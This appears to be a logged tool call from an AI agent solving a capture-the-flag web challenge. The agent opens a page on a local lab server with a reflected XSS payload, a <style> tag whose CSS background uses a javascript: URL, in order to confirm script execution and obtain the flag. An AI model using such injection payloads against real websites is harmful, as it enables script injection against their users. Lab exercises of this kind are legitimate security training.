# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~15s, 使用内置浏览器验证\u003cstyle\u003e标签XSS执行并提取flag","directly_call_identifier":"browser_verify_style_xss_execution","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","op":"open","timeout":20,"url":"http://127.0.0.1:32787/page?name=\u003cstyle\u003ebody{background:url(javascript:alert('XSS'))}\u003c/style\u003e"},"next_movements":[{"id":"firefox_screenshot_js_inject_verify","op":"doing"}]}
```

